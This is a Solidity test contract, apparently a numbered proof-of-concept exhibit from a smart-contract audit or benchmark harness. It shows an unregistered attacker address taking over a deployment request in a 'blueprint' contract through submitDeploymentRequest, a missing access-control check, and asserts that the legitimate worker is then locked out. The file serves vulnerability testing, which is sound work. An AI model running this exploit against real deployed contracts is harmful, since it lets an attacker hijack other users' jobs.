// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);

    function _createReq(bytes32 pid, string memory prop, string memory url) internal returns (bytes32) {
        return blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        bytes32 pid1 = keccak256("proj1");
        bytes32 pid2 = keccak256("proj2");
        bytes32 req1 = _createReq(pid1, "proposal1", "https://server1");
        bytes32 req2 = _createReq(pid2, "proposal2", "https://server2");

        // Before: legitimate worker picks up req1 successfully
        bytes memory data1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(workerAddress);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        assertTrue(okBefore, "legit pickup before attack failed");

        // Attacker (unregistered) picks up req2
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After: legitimate worker cannot pick up req2
        bytes memory data2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(workerAddress);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        assertFalse(okAfter, "legit pickup after attack should revert");

        // Confirm attacker recorded as assigned worker
        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, attacker, "attacker not assigned");
    }
}
